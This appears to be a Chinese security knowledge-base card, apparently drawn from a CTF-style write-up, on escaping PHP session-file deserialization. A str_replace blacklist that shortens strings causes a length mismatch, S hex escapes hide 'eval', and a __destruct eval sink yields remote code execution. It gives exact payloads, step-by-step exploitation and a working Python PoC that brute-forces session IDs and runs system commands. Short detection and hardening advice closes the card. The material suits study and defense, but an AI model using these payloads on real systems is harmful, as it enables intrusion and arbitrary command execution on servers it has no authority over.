---
id: web-php-deserialization-session-file-str-replace-blacklist-shortening-escape
title: PHP Session 文件注入 + 敏感函数名 str_replace 置空：声明长度失配致 session 反序列化边界逃逸，S 十六进制转义藏 eval 触发 __destruct RCE
type: scenario
domain: web
path: web/php/deserialization
technique: php-session-file-str-replace-shortening-boundary-escape
tags:
- php
- session
- deserialization
- str-replace
- character-escape
- s-hex
- pop-chain
- rce
cve: []
severity: critical
confidence: high
status: verified
created: '2026-12-13'
updated: '2026-12-13'
verification:
  verified_by: V1130
  verified_at: '2026-12-13T07:49:26+08:00'
  notes: 已对照15541原文及9张图逐张核对；session文件格式与图07一致，str_replace置空造成长度失配、S十六进制转义藏eval、session_key随机长度爆破对齐、二次提交借lazy_write保留缩短文件与原文脚本及图07-08一致；未复跑环境
url: /docs/web/php/deserialization/web-php-deserialization-session-file-str-replace-blacklist-shortening-escape/
draft: false
kb_aliases:
- session 文件反序列化逃逸
- str_replace 置空导致 session 长度失配
- 敏感函数黑名单置换缩短
- session_key 长度爆破对齐
- notouchitsclass __destruct eval
---

## 一句话结论

PHP 应用把用户输入写入 `$_SESSION`，随后读取 session 文件对敏感函数名（system/eval/exec 等）做 `str_replace` 置空再写回；删除使字符串实际长度小于声明长度，下次 `session_start()` 反序列化时解析器按旧长度吞掉后续结构，即可用另一个可控 session 字段伪造 `password|O:...` 对象注入；再配合 `S` 类型十六进制转义隐藏 `eval` 字样，绕过过滤器，最终由 `__destruct` 中的 `eval` 执行代码。

## 原理

- **Session 文件格式**：PHP 默认把 `$_SESSION` 序列化为 `key|serialized_value` 形式的 `sess_<PHPSESSID>` 文件，字符串形如 `s:<声明长度>:"内容";`，反序列化只信声明长度。
- **过滤器改变长度**：`SessionManager::filterSensitiveFunctions()` 读取 session 文件，对 `system/eval/exec/passthru/shell_exec/popen/proc_open` 逐个 `str_replace($func, '', $sessionData)` 置空后写回——这是“对序列化文本做缩短替换”，声明长度不会同步更新。
- **边界逃逸构造**：某 session 字段（如 username）全部由重复的 `eval` 组成，声明长度 N；过滤后内容清空但长度仍为 N，解析器会继续吞掉其后 N 字节（`";s:1:"b";...session_key|...;password|...`），在另一个可控字段（password）中预置以 `";` 开头的伪造结构，把被吞并的尾部重新解释成新的键值，注入 `password|O:...` 对象。
- **S 转义藏函数名**：恶意对象 `data` 属性写成 `S:15:"\65\76\61\6c\28\24\5f\47\45\54\5b\31\5d\29\3b"`——大写 S 支持 `\xx` 十六进制转义，解码后是 `eval($_GET[1]);`（长度按解码后 15 计）；过滤器的明文匹配看不到 `eval`，反序列化后却还原为代码。
- **随机 session_key 的长度需要爆破对齐**：`session_key|s:<随机 1-50 长度>:"<随机串>"` 位于被吞并区间，声明长度随机会改变对齐；每次换一个新 PHPSESSID 重新生成 session_key，尝试不同会话直到伪造结构的字节边界正好对齐，对象才会被解析。
- **为什么要提交两次同样数据**：第一次请求结束时 session 落盘；第二次请求中 `$_SESSION` 被赋成与读取时相同的值，在 `session.lazy_write=1`（PHP 7+ 默认）下请求结束不会重写 session 文件，于是过滤器写回的“缩短版”session 文件得以保留，下一次请求 `session_start()` 即按恶意边界解析。

## 触发条件

- 应用把用户可控数据写入 `$_SESSION`，且在同一/后续流程中读取 session 文件并做改变长度的字符串替换（置空敏感函数名、把关键词换成长度不同的串等）。
- session 文件随后会被 `session_start()`/session 解码器反序列化（同一会话的后续请求即可）。
- PHP 版本支持 `S` 类型十六进制转义（session 反序列化接受等价写法）。
- 存在可利用的魔术方法 sink（本例 `__destruct` 中 `eval($this->data)`），类名可注入（无 `allowed_classes` 白名单）。
- 随机字段（session_key）长度可变时，攻击者能用新会话反复尝试对齐。

## 利用步骤

1. 本地创建会话观察文件格式：`user|s:3:"123";session_key|s:22:"...";password|s:3:"321";`，确认写入点与 `|` 分隔结构。
2. 阅读过滤器源码，确认敏感函数名被置空（缩短量为函数名长度）；计算 username 重复次数，使删除总量等于其后固定结构前缀长度（`";s:1:"b";s:4:"test";}session_key|s:` 等）。
3. 构造 username = `eval` 重复 14 次（56 字节）；password = `";session_key|s:20:"aaaaaaaaaaaaaaaaaaaa";password|O:15:"notouchitsclass":1:{s:4:"data";S:15:"\65\76\61\6c\28\24\5f\47\45\54\5b\31\5d\29\3b";};a|s:1:"a`（类名按目标替换）。
4. 对每个候选 PHPSESSID：用该 Cookie 连发两次相同 POST（第一次落盘，第二次让过滤器处理），再 GET `dashboard.php?1=phpinfo();`；以响应长度突变（如 >10000）判断对齐成功。
5. 用命中的 PHPSESSID 请求 `dashboard.php?1=system('id');`（对象 `data` 即 `eval($_GET[1])`），执行任意命令。

## PoC

```python
import requests

session = requests.session()

def attempt(sid):
    cookies = {"PHPSESSID": sid}
    data = {
        "username": "eval" * 14,
        "password": ('";session_key|s:20:"aaaaaaaaaaaaaaaaaaaa";password|'
                     'O:15:"notouchitsclass":1:{s:4:"data";'
                     'S:15:"\\65\\76\\61\\6c\\28\\24\\5f\\47\\45\\54\\5b\\31\\5d\\29\\3b";};'
                     'a|s:1:"a"'),
    }
    session.post('http://target/index.php', cookies=cookies, data=data)
    session.post('http://target/index.php', cookies=cookies, data=data)
    res = session.get('http://target/dashboard.php', cookies=cookies, params={'1': 'phpinfo();'})
    return res.text

i = 0
while len(attempt(str(i))) <= 10000:   # 未命中则换下一个 PHPSESSID，重新随机 session_key
    i += 1

# 命中后执行命令
session.get('http://target/dashboard.php', cookies={"PHPSESSID": str(i)}, params={'1': "system('id');"})
```

## 变体与关联

- **只变方向**：替换成长串（缩短→变长）时，声明长度小于实际内容，解析器提前截断，同样可错位解析；见 [[web-php-deserialization-str-replace-length-shortening-escape]]、[[web-php-deserialization-str-replace-length-lengthening-pop-eval]]。
- **等价写法**：`S` 十六进制/八进制转义、`C:` 自定义序列化、`R:` 引用；见 [[web-php-deserialization-capital-s-hex-escape-regex-filter-bypass]]、[[web-php-deserialization-session-s-hex-escape-admin-forge]]。
- **载体差异**：本卡载体是服务端 session 文件（`|` 分隔），过滤器在 session 落盘后被应用再次处理；与客户端 Cookie session 伪造、LFI 包含 session 文件是不同链。
- **边界**：过滤器在反序列化后按结构校验、session 使用签名/自定义安全处理器、`allowed_classes` 白名单、或随机字段不可重试时，本链失效。

## 检测与防御

- 检测：请求参数中出现大量重复的敏感函数名（`evaleval...`）、session 值中出现 `";` + `|` 分隔的伪造结构、`S:` 十六进制转义；同一 IP 用递增 PHPSESSID 批量请求同一接口后紧接可疑 `?1=` 参数访问。
- 防御：不要对 session 数据做“序列化后字符串替换再反序列化”；过滤应在写入 `$_SESSION` 前对字段做语义校验；`unserialize`/session 使用 `allowed_classes` 白名单或改用 JSON 存储；移除 `__destruct`/`__wakeup` 中的 `eval` 等 sink。
- 加固：session 数据完整性签名（HMAC）；敏感函数过滤用白名单而非黑名单替换；开启 `session.use_strict_mode`。
